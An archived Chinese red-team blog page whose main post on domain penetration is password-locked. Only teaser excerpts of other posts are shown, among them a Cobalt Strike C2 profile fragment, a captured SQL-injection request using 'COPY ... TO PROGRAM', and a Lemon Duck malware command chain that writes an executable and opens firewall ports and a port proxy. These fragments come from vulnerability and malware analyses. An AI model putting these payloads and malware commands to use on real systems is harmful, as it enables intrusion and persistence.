---
title: 域渗透实战
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/1dad.html
published_at: '2020-03-30'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 域渗透
- 日常
summary: 有东西被加密了, 请输入密码查看.
license: 版权归原作者所有
content_hash: sha256:d541f36c2ce1c30943c85b2f014ea3e0304f38a51262a8b97d36f66b61ff9dd4
---

> **原文标题**：域渗透实战
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/1dad.html>
> **发布日期**：2020-03-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

您好, 这里需要密码.

[日常](/tags/%E6%97%A5%E5%B8%B8/)[域渗透](/tags/%E5%9F%9F%E6%B8%97%E9%80%8F/)

[![cover of previous post](./images/01.webp)

上一篇

CS通过CDN上线

学习下CS通过CDN上线 所需 域名*1 CDN*1 VPS*1 部署域名购买后将DNS更改为CDN服务商的DNS服务器，然后等待生效 以CF为例，生效后会给邮箱发一封邮件 然后配置解析域名 CS配置文件 C2.profile ### # @Author : Sp4ce # @Date : 2020-07-15 11:59:42 # @LastEditors : Sp4ce # @LastEditTime : 2020-07-15 15:14:57 # @Description : Challenge Everything.### set sample_name "Etumbot";set sleeptime "2000";set jitter "0";set maxdns "255";set useragent "Mozilla/5.0 (compatible; MSIE 8.0; Windows NT 6.1; T...](/p/8dee.html "CS通过CDN上线")[![cover of next post](./images/02.webp)

下一篇

通达OA任意文件上传+任意文件包含分析

通达OA官方于2020-03-13发布了安全更新，修复了任意文件上传（2013、2013adv、2015、2016、2017、V11）和文件包含（V11）漏洞，从官网下到源码解密后，简单看了下 直接看主流的2017、V11产品吧，这个系列产品有全版本的变量覆盖问题 V11、2017任意上传以2017为例 补丁文件路径：2020_A1\2017版\ispirit\im\upload.php 左侧为原始代码，右侧为补丁，可以看到直接将鉴权的文件从else里释放了出来，避免了第5行传入P值导致的权限绕过问题 继续往下看任意文件上传的问题 $TYPE = $_POST["TYPE"];//获取TYPE$DEST_UID = $_POST["DEST_UID"];//获取DEST_UID（接收方ID）$dataBack = array();if (($DEST_UID != "") && !td_verify_ids($ids)) { $dataBack = array("status&q...](/p/7f23.html "通达OA任意文件上传+任意文件包含分析")

相关推荐

[![cover](./images/03.webp)

2023-02-02

esxi8安装群晖踩坑记

安装安装部分参考https://wp.gxnas.com/12245.html、https://wp.gxnas.com/12800.html/comment-page-1 坑1. esxi8无法添加硬盘问题在esxi8.0中添加现有硬盘时会出现无法添加问题 解决方法在esxi中存储->数据浏览器->存储库->创建文件夹，上传arpl的2个vmdk文件 然后**正常创建虚拟机（虚机名称与上一步文件夹名称保持一致）**执行到这一步 删除自带硬盘，然后点添加硬盘->现有硬盘选择arpl盘，确定 此时会报错，新添加硬盘类似如下 此时点击下一步->左侧菜单自定义设置（或上一步）->下一步->完成 此时查看创建好的虚机，硬盘被正常挂载 2.启动找不到引导经过上一步创建好的虚机此时启动会出现找不到引导 解决方法在上一步创建虚机时选择引导选项为BIOS并配置下一次启动强制进入BIOS 调整启动项如下 3. 安装卡56%，报错loader disk neither USB or DOM 硬盘控制器位置问题，关机调整硬盘控制器位置为SATA...](/p/ebae.html "esxi8安装群晖踩坑记")[![cover](./images/04.webp)

2021-02-27

CVE-2021-21972 复现和分析

0x01 背景vSphere是VMware推出的虚拟化平台套件，包含ESXi、vCenter Server等一系列的软件。其中vCenter Server为 ESXi的控制中心，可从单一控制点统一管理数据中心的所有vSphere主机和虚拟机，使得IT管理员能够提高控制能力，简化入场任务，并降低IT环境的管理复杂性与成本。 vSphere Client（HTML5）在vCenter Server插件中存在一个远程执行代码漏洞。未授权的攻击者可以通过开放443端口的服务器向vCenter Server发送精心构造的请求，从而在服务器上写入webshell，最终造成远程任意代码执行。 0x02 代码分析vCenter Server的vROPS插件的API未经过鉴权，存在一些敏感接口。其中 uploadova 接口存在一个上传 OVA 文件的功能： @RequestMapping( value = {"/uploadova"}, method = {RequestMethod.POST})public void uplo...](/p/7cb6.html "CVE-2021-21972 复现和分析")[![cover](./images/01.webp)

2021-04-27

天擎部分漏洞

在某大型活动中捕获到了天擎（QAX Skylar）的几个0day，跟代码审了下 0x01 第一类活动期间在WAF上拦截到一枚注入，数据包如下 POST /api/upload_client_conf.json?mid=马赛克 HTTP/1.1Host: 马赛克User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.88 Safari/537.36Accept-Encoding: gzip, deflateAccept: */*Connection: keep-aliveContent-Length: 128Content-Type: application/json{"summary": {"0": {"nickname": "cpu='1';CopY(sElEct 1)TO pRogRAM ...](/p/a062.html "天擎部分漏洞")[![cover](./images/05.webp)

2019-08-12

QQ客户端一处BUG

无意中发现的一处问题 详情因为我电脑安装的flash不是国版的（不是那个某公司二次打包后的）直接安装的adobe官网的导致一些应用无法使用，比如QQ客户端的空间选项卡中的上传图片功能 然后呢，点击时会跳转到aodobe官网 验证猜想，QQ集成了几个web页面，那么如果把aodobe官网重定向呢？ 先获取下访问的域名，这点可以用wireshark抓出来 本地hosts再改下，再架个web服务器 再写个html文件，放置于于/www/go/getflashGeoError/ HTML代码如下 <!DOCTYPE html><html lang="en"><head> <meta charset="UTF-8"> <meta name="viewport" content="width=device-width, initial-scale=1.0"> <meta http-equiv="X-UA-C...](/p/7f02.html "QQ客户端一处BUG")[![cover](./images/06.webp)

2025-09-09

ALLATORI反混淆尝试

项目中遇到一套经过ALLATORI混淆的代码，由于市面上没有类似的反混淆工具，花了几天在Google Gemini 2.5 pro的帮助下实现了一套完整的通用反混淆脚本 特征经过ALLATORI混淆的文件最明显的特征是代码中含有ALLATORIxDEMO，如 a.g.info(VelcroMessageConsumer.ALLATORIxDEMO("彞剖丶序甥戍逗讴彘皟lxn~~hYtf~c昴含両穷！vf!丠庙申戛送订彎lxn~~hYtf~c昴含远朒！vf"), var3, var4); 跟进去会发现这个的解密逻辑，比如这个VelcroMessageConsumer.ALLATORIxDEMO就可以在代码头部找到对应的导入的类 import com.xxx.base.msg.xxxMessageConsumer; 定位到具体类后会发现这个类里面包含了使用的解密方法ALLATORIxDEMO public class VelcroMessageConsumer { private EventMessage H; private WXMess...](/p/2391.html "ALLATORI反混淆尝试")[![cover](./images/07.webp)

2021-01-05

柠檬鸭组织样本分析

起因 分析1.txt文本内容如下 cmd /c echo RmMrcM >> c:\windows\temp\msInstall.exe&echo copy /y c:\windows\temp\msInstall.exe c:\windows\kNnk.exe>c:/windows/temp/p.bat&echo "*" >c:\windows\temp\eb.txt&echo netsh interface ipv6 install >>c:/windows/temp/p.bat &echo netsh firewall add portopening tcp 65532 DNS2 >>c:/windows/temp/p.bat&echo netsh interface portproxy add v4tov4 listenport=65532 connectaddress=1.1.1.1 connectport=53 >>c:/windows/temp/...](/p/6d37.html "柠檬鸭组织样本分析")

---

评论

目录
